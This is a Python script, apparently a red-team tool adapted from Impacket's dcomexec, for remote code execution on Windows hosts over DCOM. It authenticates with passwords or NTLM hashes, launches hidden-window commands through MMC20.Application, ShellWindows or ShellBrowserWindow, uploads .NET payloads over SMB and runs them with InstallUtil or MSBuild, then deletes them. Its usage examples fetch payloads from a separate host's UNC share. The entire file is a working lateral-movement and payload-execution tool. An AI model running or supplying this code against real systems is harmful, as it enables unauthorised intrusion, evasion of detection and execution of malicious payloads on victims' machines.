#!/usr/bin/env python3
"""
DCOM .NET Reflective Loader - Working Implementation

Based on Impacket's dcomexec.py implementation.

Author: Security Research
Purpose: Red Team / Penetration Testing Education
"""

import sys
import logging
from impacket import uuid
from impacket.dcerpc.v5.dcomrt import DCOMConnection
from impacket.dcerpc.v5.dcom.oaut import (
    IID_IDispatch, 
    IDispatch, 
    DISPPARAMS,
    VARIANT,
    VARENUM,
    DISPATCH_PROPERTYGET,
    DISPATCH_METHOD,
    string_to_bin
)
from impacket.dcerpc.v5.dcomrt import (
    OBJREF, 
    FLAGS_OBJREF_CUSTOM, 
    OBJREF_CUSTOM, 
    OBJREF_HANDLER,
    OBJREF_STANDARD, 
    OBJREF_EXTENDED, 
    FLAGS_OBJREF_HANDLER, 
    FLAGS_OBJREF_STANDARD, 
    FLAGS_OBJREF_EXTENDED,
    IRemUnknown2, 
    INTERFACE
)
from impacket.dcerpc.v5.dtypes import NULL

logging.basicConfig(level=logging.INFO, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# CLSIDs
CLSID_MMC20 = '49B2791A-B1AE-4C90-9B8E-E860BA07F889'
CLSID_ShellWindows = '9BA05972-F6A8-11CF-A442-00A0C90A8F39'
CLSID_ShellBrowserWindow = 'C08AFD90-F2A1-11D1-8455-00A0C91F3880'


class DCOMDotNetLoader:
    """
    Load and execute .NET assembly via DCOM
    Based on Impacket's dcomexec.py
    """
    
    def __init__(self, target: str, username: str, password: str, 
                 domain: str = '', hashes: str = None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            if ':' in hashes:
                self.lmhash, self.nthash = hashes.split(':')
            else:
                self.nthash = hashes
            
        self.dcom = None
        
    def connect(self) -> bool:
        """Connect to target via DCOM"""
        logger.info(f"Connecting to {self.target}...")
        try:
            self.dcom = DCOMConnection(
                self.target,
                self.username,
                self.password,
                self.domain,
                self.lmhash,
                self.nthash
            )
            logger.info("[+] Connected")
            return True
        except Exception as e:
            logger.error(f"[-] Connection failed: {e}")
            return False
            
    def disconnect(self):
        """Disconnect DCOM"""
        if self.dcom:
            try:
                self.dcom.disconnect()
            except:
                pass
                
    def getInterface(self, interface, resp):
        """Extract interface from DCOM response - from impacket dcomexec"""
        objRefType = OBJREF(b''.join(resp))['flags']
        objRef = None
        if objRefType == FLAGS_OBJREF_CUSTOM:
            objRef = OBJREF_CUSTOM(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_HANDLER:
            objRef = OBJREF_HANDLER(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_STANDARD:
            objRef = OBJREF_STANDARD(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_EXTENDED:
            objRef = OBJREF_EXTENDED(b''.join(resp))
        else:
            logger.error("Unknown OBJREF Type! 0x%x" % objRefType)
            return None

        return IRemUnknown2(
            INTERFACE(interface.get_cinstance(), None, interface.get_ipidRemUnknown(), objRef['std']['ipid'],
                      oxid=objRef['std']['oxid'], oid=objRef['std']['oxid'],
                      target=interface.get_target()))
                
    def execute_shellcommand(self, command: str, method: str = 'mmc') -> bool:
        """
        Execute command via DCOM
        
        Methods:
        - mmc: MMC20.Application
        - shellwindows: ShellWindows
        - shellbrowser: ShellBrowserWindow
        """
        try:
            if method == 'mmc':
                return self._exec_via_mmc(command)
            elif method == 'shellwindows':
                return self._exec_via_shellwindows(command)
            elif method == 'shellbrowser':
                return self._exec_via_shellbrowser(command)
            else:
                logger.error(f"Unknown method: {method}")
                return False
        except Exception as e:
            logger.error(f"Execution failed: {e}")
            import traceback
            traceback.print_exc()
            return False
            
    def _exec_via_mmc(self, command: str) -> bool:
        """Execute via MMC20.Application - based on impacket dcomexec"""
        logger.info("Executing via MMC20.Application...")
        
        # Create empty DISPPARAMS for property get
        dispParams = DISPPARAMS(None, False)
        dispParams['rgvarg'] = NULL
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 0
        dispParams['cNamedArgs'] = 0
        
        # Create MMC20.Application instance
        iInterface = self.dcom.CoCreateInstanceEx(
            string_to_bin(CLSID_MMC20),
            IID_IDispatch
        )
        iMMC = IDispatch(iInterface)
        
        # Get Document property
        resp = iMMC.GetIDsOfNames(('Document',))
        resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        # Get IDispatch for Document
        iDocument = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get ActiveView property
        resp = iDocument.GetIDsOfNames(('ActiveView',))
        resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        # Get IDispatch for ActiveView
        iActiveView = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get ExecuteShellCommand method ID
        pExecuteShellCommand = iActiveView.GetIDsOfNames(('ExecuteShellCommand',))[0]
        
        # Parse command into exe and args
        if ' ' in command:
            parts = command.split(' ', 1)
            exe = parts[0]
            args = parts[1]
        else:
            exe = command
            args = ''
        
        # Build DISPPARAMS for ExecuteShellCommand
        # ExecuteShellCommand(Command, Directory, Parameters, WindowState)
        dispParams = DISPPARAMS(None, False)
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 4
        dispParams['cNamedArgs'] = 0
        
        # arg0: Command (exe)
        arg0 = VARIANT(None, False)
        arg0['clSize'] = 5
        arg0['vt'] = VARENUM.VT_BSTR
        arg0['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg0['_varUnion']['bstrVal']['asData'] = exe
        
        # arg1: Directory (pwd)
        arg1 = VARIANT(None, False)
        arg1['clSize'] = 5
        arg1['vt'] = VARENUM.VT_BSTR
        arg1['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg1['_varUnion']['bstrVal']['asData'] = 'C:\\Windows\\System32'
        
        # arg2: Parameters (args)
        arg2 = VARIANT(None, False)
        arg2['clSize'] = 5
        arg2['vt'] = VARENUM.VT_BSTR
        arg2['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg2['_varUnion']['bstrVal']['asData'] = args
        
        # arg3: WindowState ('7' = hidden)
        arg3 = VARIANT(None, False)
        arg3['clSize'] = 5
        arg3['vt'] = VARENUM.VT_BSTR
        arg3['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg3['_varUnion']['bstrVal']['asData'] = '7'
        
        # Arguments in reverse order
        dispParams['rgvarg'].append(arg3)
        dispParams['rgvarg'].append(arg2)
        dispParams['rgvarg'].append(arg1)
        dispParams['rgvarg'].append(arg0)
        
        logger.info(f"[*] Executing: {exe} {args}")
        iActiveView.Invoke(pExecuteShellCommand, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])
        
        logger.info("[+] Command executed")
        return True
        
    def _exec_via_shellwindows(self, command: str) -> bool:
        """Execute via ShellWindows"""
        logger.info("Executing via ShellWindows...")
        
        dispParams = DISPPARAMS(None, False)
        dispParams['rgvarg'] = NULL
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 0
        dispParams['cNamedArgs'] = 0
        
        iInterface = self.dcom.CoCreateInstanceEx(
            string_to_bin(CLSID_ShellWindows),
            IID_IDispatch
        )
        iMMC = IDispatch(iInterface)
        
        # Get Item(0)
        resp = iMMC.GetIDsOfNames(('Item',))
        resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_METHOD, dispParams, 0, [], [])
        
        iItem = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get Document
        resp = iItem.GetIDsOfNames(('Document',))
        resp = iItem.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        iDocument = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get Application
        resp = iDocument.GetIDsOfNames(('Application',))
        resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        iApplication = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get ShellExecute method ID
        pShellExecute = iApplication.GetIDsOfNames(('ShellExecute',))[0]
        
        # Parse command
        if ' ' in command:
            parts = command.split(' ', 1)
            exe = parts[0]
            args = parts[1]
        else:
            exe = command
            args = ''
        
        # Build DISPPARAMS for ShellExecute
        # ShellExecute(File, vArgs, vDir, vOperation, vShow)
        dispParams = DISPPARAMS(None, False)
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 5
        dispParams['cNamedArgs'] = 0
        
        arg0 = VARIANT(None, False)
        arg0['clSize'] = 5
        arg0['vt'] = VARENUM.VT_BSTR
        arg0['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg0['_varUnion']['bstrVal']['asData'] = exe
        
        arg1 = VARIANT(None, False)
        arg1['clSize'] = 5
        arg1['vt'] = VARENUM.VT_BSTR
        arg1['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg1['_varUnion']['bstrVal']['asData'] = args
        
        arg2 = VARIANT(None, False)
        arg2['clSize'] = 5
        arg2['vt'] = VARENUM.VT_BSTR
        arg2['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg2['_varUnion']['bstrVal']['asData'] = 'C:\\Windows\\System32'
        
        arg3 = VARIANT(None, False)
        arg3['clSize'] = 5
        arg3['vt'] = VARENUM.VT_BSTR
        arg3['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg3['_varUnion']['bstrVal']['asData'] = ''
        
        arg4 = VARIANT(None, False)
        arg4['clSize'] = 5
        arg4['vt'] = VARENUM.VT_BSTR
        arg4['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg4['_varUnion']['bstrVal']['asData'] = '0'
        
        dispParams['rgvarg'].append(arg4)
        dispParams['rgvarg'].append(arg3)
        dispParams['rgvarg'].append(arg2)
        dispParams['rgvarg'].append(arg1)
        dispParams['rgvarg'].append(arg0)
        
        logger.info(f"[*] Executing: {exe} {args}")
        iApplication.Invoke(pShellExecute, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])
        
        logger.info("[+] Command executed")
        return True
        
    def _exec_via_shellbrowser(self, command: str) -> bool:
        """Execute via ShellBrowserWindow"""
        logger.info("Executing via ShellBrowserWindow...")
        
        dispParams = DISPPARAMS(None, False)
        dispParams['rgvarg'] = NULL
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 0
        dispParams['cNamedArgs'] = 0
        
        iInterface = self.dcom.CoCreateInstanceEx(
            string_to_bin(CLSID_ShellBrowserWindow),
            IID_IDispatch
        )
        iMMC = IDispatch(iInterface)
        
        # Get Document
        resp = iMMC.GetIDsOfNames(('Document',))
        resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        iDocument = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get Application
        resp = iDocument.GetIDsOfNames(('Application',))
        resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
        
        iApplication = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
        
        # Get ShellExecute method ID
        pShellExecute = iApplication.GetIDsOfNames(('ShellExecute',))[0]
        
        # Parse command
        if ' ' in command:
            parts = command.split(' ', 1)
            exe = parts[0]
            args = parts[1]
        else:
            exe = command
            args = ''
        
        # Build DISPPARAMS
        dispParams = DISPPARAMS(None, False)
        dispParams['rgdispidNamedArgs'] = NULL
        dispParams['cArgs'] = 5
        dispParams['cNamedArgs'] = 0
        
        arg0 = VARIANT(None, False)
        arg0['clSize'] = 5
        arg0['vt'] = VARENUM.VT_BSTR
        arg0['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg0['_varUnion']['bstrVal']['asData'] = exe
        
        arg1 = VARIANT(None, False)
        arg1['clSize'] = 5
        arg1['vt'] = VARENUM.VT_BSTR
        arg1['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg1['_varUnion']['bstrVal']['asData'] = args
        
        arg2 = VARIANT(None, False)
        arg2['clSize'] = 5
        arg2['vt'] = VARENUM.VT_BSTR
        arg2['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg2['_varUnion']['bstrVal']['asData'] = 'C:\\Windows\\System32'
        
        arg3 = VARIANT(None, False)
        arg3['clSize'] = 5
        arg3['vt'] = VARENUM.VT_BSTR
        arg3['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg3['_varUnion']['bstrVal']['asData'] = ''
        
        arg4 = VARIANT(None, False)
        arg4['clSize'] = 5
        arg4['vt'] = VARENUM.VT_BSTR
        arg4['_varUnion']['tag'] = VARENUM.VT_BSTR
        arg4['_varUnion']['bstrVal']['asData'] = '0'
        
        dispParams['rgvarg'].append(arg4)
        dispParams['rgvarg'].append(arg3)
        dispParams['rgvarg'].append(arg2)
        dispParams['rgvarg'].append(arg1)
        dispParams['rgvarg'].append(arg0)
        
        logger.info(f"[*] Executing: {exe} {args}")
        iApplication.Invoke(pShellExecute, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])
        
        logger.info("[+] Command executed")
        return True
        
    def execute_assembly_via_installutil(self, assembly_bytes: bytes,
                                          smb_share: str = None) -> bool:
        r"""
        Execute .NET assembly using InstallUtil (LOLBin)
        """
        if smb_share:
            return self._exec_assembly_unc(assembly_bytes, smb_share)
        else:
            return self._exec_assembly_temp(assembly_bytes)
            
    def execute_via_msbuild(self, csproj_bytes: bytes, smb_share: str = None) -> bool:
        r"""
        Execute .NET code using MSBuild (LOLBin)
        
        Options:
        1. If smb_share specified: Execute from UNC path (no file on disk)
        2. If no smb_share: Upload to temp, execute, delete
        """
        if smb_share:
            return self._exec_msbuild_unc(smb_share)
        else:
            return self._exec_msbuild_temp(csproj_bytes)
            
    def _exec_msbuild_unc(self, smb_share: str) -> bool:
        r"""Execute MSBuild from UNC path"""
        logger.info("Executing MSBuild from UNC: " + smb_share)
        
        command = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe " + smb_share
        
        return self.execute_shellcommand(command)
        
    def _exec_msbuild_temp(self, csproj_bytes: bytes) -> bool:
        r"""Execute MSBuild from temp location"""
        from impacket.smbconnection import SMBConnection
        import random
        import string
        import time
        
        filename = ''.join(random.choices(string.ascii_lowercase, k=8)) + '.csproj'
        remote_path = "C:\\Windows\\Temp\\" + filename
        smb_path = "Windows\\Temp\\" + filename
        
        logger.info("Writing csproj to " + remote_path + "...")
        
        try:
            smb = SMBConnection(self.target, self.target)
            smb.login(self.username, self.password, self.domain, self.lmhash, self.nthash)
            
            share = "C$"
            tid = smb.connectTree(share)
            fid = smb.createFile(tid, smb_path)
            smb.writeFile(tid, fid, csproj_bytes)
            smb.closeFile(tid, fid)
            
            logger.info("[+] csproj written")
            
            command = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe " + remote_path
            success = self.execute_shellcommand(command)
            
            # Wait for MSBuild to complete before cleanup
            logger.info("[*] Waiting for execution to complete...")
            time.sleep(5)
            
            # Cleanup
            logger.info("Cleaning up...")
            try:
                smb.deleteFile(share, smb_path)
                logger.info("[+] File deleted")
            except Exception as e:
                logger.warning("[-] Cleanup failed: " + str(e))
                
            smb.disconnectTree(tid)
            smb.close()
            
            return success
            
        except Exception as e:
            logger.error("[-] SMB operation failed: " + str(e))
            import traceback
            traceback.print_exc()
            return False
            
    def _exec_assembly_unc(self, assembly_bytes: bytes, smb_share: str) -> bool:
        r"""Execute assembly from UNC path"""
        logger.info(f"Executing assembly from UNC: {smb_share}")
        
        command = f"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U {smb_share}"
        
        return self.execute_shellcommand(command)
        
    def _exec_assembly_temp(self, assembly_bytes: bytes) -> bool:
        r"""Execute assembly from temp location"""
        from impacket.smbconnection import SMBConnection
        import random
        import string
        import time
        
        filename = ''.join(random.choices(string.ascii_lowercase, k=8)) + '.dll'
        remote_path = "C:\\Windows\\Temp\\" + filename
        smb_path = "Windows\\Temp\\" + filename
        
        logger.info("Writing assembly to " + remote_path + "...")
        
        try:
            smb = SMBConnection(self.target, self.target)
            smb.login(self.username, self.password, self.domain, self.lmhash, self.nthash)
            
            share = "C$"
            tid = smb.connectTree(share)
            fid = smb.createFile(tid, smb_path)
            smb.writeFile(tid, fid, assembly_bytes)
            smb.closeFile(tid, fid)
            
            logger.info("[+] Assembly written")
            
            command = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U " + remote_path
            success = self.execute_shellcommand(command)
            
            # Wait for InstallUtil to complete before cleanup
            logger.info("[*] Waiting for execution to complete...")
            time.sleep(5)
            
            # Cleanup
            logger.info("Cleaning up...")
            try:
                smb.deleteFile(share, smb_path)
                logger.info("[+] File deleted")
            except Exception as e:
                logger.warning("[-] Cleanup failed: " + str(e))
                
            smb.disconnectTree(tid)
            smb.close()
            
            return success
            
        except Exception as e:
            logger.error("[-] SMB operation failed: " + str(e))
            import traceback
            traceback.print_exc()
            return False


def main():
    import argparse
    
    parser = argparse.ArgumentParser(
        description='DCOM .NET Assembly Loader',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=r'''
Examples:
  # InstallUtil with temp file (uploads DLL, executes, deletes)
  %(prog)s 192.168.1.10 -d CORP -u admin -p 'Pass' -a payload.dll -m installutil
  
  # InstallUtil with UNC path (no file on target)
  %(prog)s 192.168.1.10 -d CORP -u admin -p 'Pass' -a payload.dll -m installutil -s '\\192.168.1.5\share\payload.dll'
  
  # MSBuild with temp file (uploads csproj, executes, deletes)
  %(prog)s 192.168.1.10 -d CORP -u admin -p 'Pass' -a payload.csproj -m msbuild
  
  # MSBuild with UNC path (no file on target)
  %(prog)s 192.168.1.10 -d CORP -u admin -p 'Pass' -a payload.csproj -m msbuild -s '\\192.168.1.5\share\payload.csproj'
  
  # Direct command execution
  %(prog)s 192.168.1.10 -d CORP -u admin -p 'Pass' -c 'whoami' -m mmc
        '''
    )
    parser.add_argument('target', help='Target IP/hostname')
    parser.add_argument('-d', '--domain', default='', help='Domain')
    parser.add_argument('-u', '--username', required=True, help='Username')
    parser.add_argument('-p', '--password', default='', help='Password')
    parser.add_argument('-H', '--hashes', help='NTLM hashes')
    parser.add_argument('-a', '--assembly', help='.NET assembly file (DLL for installutil, csproj for msbuild)')
    parser.add_argument('-c', '--command', help='Command to execute')
    parser.add_argument('-s', '--smb-share', help='UNC path for remote file (no file written to target)')
    parser.add_argument('-m', '--method', default='mmc', 
                        choices=['mmc', 'shellwindows', 'shellbrowser', 'installutil', 'msbuild'],
                        help='Execution method (default: mmc)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('--delay', type=int, default=5, help='Delay in seconds before cleanup (default: 5)')
    
    args = parser.parse_args()
    
    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)
    
    loader = DCOMDotNetLoader(
        args.target,
        args.username,
        args.password,
        args.domain,
        args.hashes
    )
    
    if not loader.connect():
        sys.exit(1)
        
    try:
        if args.command:
            # Direct command execution
            success = loader.execute_shellcommand(args.command, args.method)
            
        elif args.assembly:
            # Read assembly/csproj file
            with open(args.assembly, 'rb') as f:
                file_bytes = f.read()
                
            if args.method == 'installutil':
                success = loader.execute_assembly_via_installutil(
                    file_bytes, 
                    args.smb_share
                )
            elif args.method == 'msbuild':
                success = loader.execute_via_msbuild(
                    file_bytes,
                    args.smb_share
                )
            else:
                # Default to installutil for other DCOM methods
                success = loader.execute_assembly_via_installutil(file_bytes)
        else:
            logger.error("Specify --command or --assembly")
            success = False
            
    finally:
        loader.disconnect()
        
    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()